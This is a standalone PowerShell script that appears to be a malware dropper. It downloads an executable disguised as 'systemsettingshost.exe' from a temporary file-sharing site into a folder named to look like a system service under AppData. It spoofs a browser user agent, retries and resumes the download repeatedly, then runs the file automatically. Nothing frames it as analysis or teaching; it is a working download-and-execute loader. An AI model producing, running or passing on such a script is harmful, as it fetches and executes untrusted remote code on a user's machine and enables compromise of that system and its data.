$ErrorActionPreference='Stop';$ProgressPreference='SilentlyContinue'
[Net.ServicePointManager]::SecurityProtocol=3072 -bor 12288
$u='https://tmpfiles.org/w4ApGj0QeROv/systemsettingshost.exe';$d="$env:APPDATA\CoreHostServices"
New-Item $d -ItemType Directory -Force|Out-Null;$n=[IO.Path]::GetFileName(([Uri]$u).LocalPath);$o="$d\$n";$e=[regex]::Escape($n)
Add-Type -AssemblyName System.Net.Http;$c=[Net.Http.HttpClient]::new();$c.DefaultRequestHeaders.UserAgent.ParseAdd('Mozilla/5.0')
switch(([Uri]$u).Host.ToLower()){
'onlyfiles.com'{$r=[regex]::Match($c.GetStringAsync($u).Result,"https://onlyfiles\.com/dl/[^"" ]+/$e").Value;if(!$r){throw "No link"}}
'tmpfiles.org'{$p=try{$c.GetStringAsync($u).Result}catch{};$m=[regex]::Match("$p","https?://[^""'\s<>]+/dl/[^""'\s<>]*$e");$r=if($m.Success){$m.Value}else{$u -replace 'tmpfiles\.org/','tmpfiles.org/dl/'}}
default{throw "Host"}
}
$buf=New-Object byte[] 524288;$ok=$false;$try=0
while(-not $ok -and $try -lt 50){$try++
$pos=if(Test-Path $o){(Get-Item $o).Length}else{0}
try{$rq=[Net.Http.HttpRequestMessage]::new('GET',$r)
if($pos -gt 0){$rq.Headers.Range=[Net.Http.Headers.RangeHeaderValue]::new($pos,$null)}
$rs=$c.SendAsync($rq,1).Result;$rs.EnsureSuccessStatusCode()
if($rs.Content.Headers.ContentType.MediaType -like 'text/html*'){throw "HTML"}
$tot=$rs.Content.Headers.ContentLength
$in=$rs.Content.ReadAsStreamAsync().Result
$out=[IO.FileStream]::new($o,[IO.FileMode]::OpenOrCreate,[IO.FileAccess]::Write,[IO.FileShare]::ReadWrite)
$out.Seek($pos,[IO.SeekOrigin]::Begin)|Out-Null
try{while(($k=$in.Read($buf,0,$buf.Length)) -gt 0){$out.Write($buf,0,$k);$pos+=$k}}
finally{$out.Dispose();$in.Dispose();$rs.Dispose()}
if(!$tot -or $pos -ge $tot){$ok=$true}}
catch{Start-Sleep -Milliseconds ([Math]::Min(5000,$try*500))}}
$c.Dispose();if(-not $ok){throw "Incomplete"}

$sizeMB = [math]::Round(((Get-Item -LiteralPath $o).Length / 1MB), 2)
Write-Host "Saved: $o ($sizeMB MB)"

# Invoke the downloaded executable after verifying it exists
if (Test-Path -LiteralPath $o) {
    Start-Process -FilePath $o -WorkingDirectory $d
}
